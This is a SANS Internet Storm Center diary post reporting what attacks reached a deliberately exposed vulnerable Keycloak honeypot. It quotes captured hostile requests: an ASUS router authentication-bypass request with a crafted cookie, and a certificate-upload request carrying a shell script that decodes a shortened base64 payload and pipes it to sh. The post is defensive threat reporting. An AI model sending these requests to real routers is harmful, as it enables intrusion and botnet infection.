---
title: Exposing a Vulnerable Keycloak Server to the Internet, (Fri, Dec 4th)
url: https://isc.sans.edu/diary/rss/33576
source: SANS Internet Storm Center, InfoCON: green
date: 2026-12-04
fetch_date: 2026-12-05T10:02:57.597561
---

# Exposing a Vulnerable Keycloak Server to the Internet, (Fri, Dec 4th)

# [Internet Storm Center](/)

[Sign In](/login.html)
[Sign Up](/register.html)

Handler on Duty: [Johannes Ullrich](/handler_list.html#johannes-ullrich "Johannes Ullrich")

Threat Level: [green](/infocon.html)

* [previous](/diary/33570)

Click [HERE](https://www.sans.org/profiles/dr-johannes-ullrich) to learn more about classes Johannes is teaching for SANS

# [Exposing a Vulnerable Keycloak Server to the Internet](/forums/diary/Exposing%2Ba%2BVulnerable%2BKeycloak%2BServer%2Bto%2Bthe%2BInternet/33576/)

**Published**: 2026-12-04. **Last Updated**: 2026-12-04 17:26:31 UTC
**by** [Johannes Ullrich](https://isc.sans.edu/handler_list.html#johannes-ullrich) (Version: 1)

[0 comment(s)](/diary/Exposing%2Ba%2BVulnerable%2BKeycloak%2BServer%2Bto%2Bthe%2BInternet/33576/#comments)

About two weeks ago, the "Java4Shell" vulnerability was announced and patched (CVE-2026-114938). This memory corruption vulnerability in Java's BASE64 decoder can be exploited by passing specially crafted BASE64 strings to a Java application. Web applications do, of course, love to use BASE64, and are often exposed. One application specifically identified as vulnerable and exploitable was Keycloak. So I decided to expose a vulnerable Keycloak instance to the internet to see what happens. Below is the summary of the attacks we have seen.

The setup used Keycloak behind a mitmproxy. I like mitmproxy as it logs complete requests in easy-to-parse JSON, and it does allow me to offer a proper TLS configuration to the attacker, not asking them to risk their l33t spl01ts by exposing them in the clear.

No, I did not see ANY Java4Shell exploits. Of approximately 30,000 requests, only 1,532 were specific to Keycloak. Of those, many came from internet-wide "research" scans such as Palo Alto's Cortex Xpanse, or were otherwise classified as reconnaissance aimed at identifying the Keycloak version and configuration.

Vulnerability Scan10,797Generic fingerprinting (/, favicon, robots, in7,078ASUS router CVE/brute force6,454Citrix/Fortinet/Exchange/VPN probes1,957Keycloak console/realm/asset recon1,252Secrets/config file hunting (.env, .git)1,187CMS/admin-panel hunting (WordPress, cPanel, ge988API/debug/framework probing (GraphQL, actuator977Keycloak recon scans (/auth, /keycloak276Odd HTTP verbs91Admin-cli password guess4

(red: Keycloak Specific)

Only four requests attempted to log in. Oddly enough, the most common attack targeted ASUS routers, not Keycloak:

> `GET /SETTINGS.CFG HTTP/1.1
> Host: [redacted]:8443
> User-Agent: asusrouter--
> Connection: close
> Cookie: asus_token=\0Invalid; clickedItem_tab=0
> Referer: https://[redacted]:8443
> Accept-Encoding: gzip`

This is a simple authentication-bypass vulnerability that is currently being heavily exploited.

I did find 13 distinct BASE64 encoded payloads. But none of them indicates Java4Shell. ASUS is again featured prominently with requests like:

> SETROOTCERTIFICATE /favicon.ico/ HTTP/1.0
> Host: 73.148.200.126
> Content-Length: 935
> Connection: close
>
> <?xml version="1.0" encoding="UTF-8" standalone="yes" ?><content><key>-----BEGIN RSA PRIVATE KEY-----id</key><cert>#!/bin/sh
> #-----BEGIN CERTIFICATE-----
>
> echo YT1YN2..[part omitted]...tkb25l|base64 -d|sh
> </cert><intermediate\_crt>-----BEGIN CERTIFICATE-----</intermediate\_crt></content>

This somewhat odd "SETROOTCERTIFICATE" can be used on affected ASUS routers running AICloud. I shortened the base64 part for readability. In short, it is a botnet that replicates and is unrelated to Java.

In addition, some Next.JS/React Server payload, and of course scans for credential files, some of which appear to use Base64 encoding to brute-force authentication headers.

Lesson to me: Some old random ASUS router that an employee may have left behind in your network ("I just wanted WiFi in the office") is more likely to do you in than the latest Java4Shell hype vulnerability.

--
Johannes B. Ullrich, Ph.D. , Dean of Research, [SANS.edu](https://sans.edu)
[Twitter](https://jbu.me/164)|![](https://isc.sans.edu/diaryimages/images/Screenshot%202026-12-04%20at%2012_25_25%E2%80%AFPM.png)

Keywords: [keycloak java4shell asus](/tag.html?tag=keycloak java4shell asus)

[0 comment(s)](/diary/Exposing%2Ba%2BVulnerable%2BKeycloak%2BServer%2Bto%2Bthe%2BInternet/33576/#comments)

Click [HERE](https://www.sans.org/profiles/dr-johannes-ullrich) to learn more about classes Johannes is teaching for SANS

* [previous](/diary/33570)

### Comments

[Login here to join the discussion.](/login)

Top of page

×

![modal content]()

[Diary Archives](/diaryarchive.html)

* [![SANS.edu research journal](https://isc.sans.edu/images/researchjournal5.png)](/j/research)
* [Homepage](/index.html)
* [Diaries](/diaryarchive.html)
* [Podcasts](/podcast.html)
* [Jobs](/jobs)
* [Data](/data)
  + [TCP/UDP Port Activity](/data/port.html)
  + [Port Trends](/data/trends.html)
  + [SSH/Telnet Scanning Activity](/data/ssh.html)
  + [Weblogs](/weblogs)
  + [Domains](/data/domains.html)
  + [Threat Feeds Activity](/data/threatfeed.html)
  + [Threat Feeds Map](/data/threatmap.html)
  + [Useful InfoSec Links](/data/links.html)
  + [Presentations & Papers](/data/presentation.html)
  + [Research Papers](/data/researchpapers.html)
  + [API](/api)
* [Tools](/tools/)
  + [DShield Sensor](/howto.html)
  + [DNS Looking Glass](/tools/dnslookup)
  + [Honeypot (RPi/AWS)](/tools/honeypot)
  + [InfoSec Glossary](/tools/glossary)
* [Contact Us](/contact.html)
  + [Contact Us](/contact.html)
  + [About Us](/about.html)
  + [Handlers](/handler_list.html)* [About Us](/about.html)

[Slack Channel](/slack/index.html)

[Mastodon](https://infosec.exchange/%40sans_isc)

[Bluesky](https://bsky.app/profile/sansisc.bsky.social)

[X](https://twitter.com/sans_isc)

![](/adimg.html?id=)

© 2026 SANS™ Internet Storm Center
Developers: We have an [API](/api/) for you!   [![Creative Commons License](/images/cc.png)](https://creativecommons.org/licenses/by-nc-sa/4.0/)

* [Link To Us](/linkback.html)
* [About Us](/about.html)
* [Handlers](/handler_list.html)
* [Privacy Policy](/privacy.html)